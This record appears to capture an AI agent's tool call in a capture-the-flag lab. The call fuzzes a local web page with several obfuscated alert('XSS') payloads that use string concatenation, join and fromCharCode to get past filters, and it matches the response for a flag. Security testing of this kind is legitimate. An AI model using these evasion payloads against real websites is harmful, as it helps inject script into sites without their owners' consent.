# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"max-requests":5,"query":{"name":"{{list::row(alert('X'+'S'+'S')|alert('XS'.concat('S'))|alert(['XS','S'].join(''))|alert(88,83,83)|alert('XS'+String.fromCharCode(83)))}}","save-packet":false},"regexp-match":"success_triangle|Oops|Failed|flag","url":"http://127.0.0.1:32847/page"},"identifier":"batch_concat_engine_variants"}
```

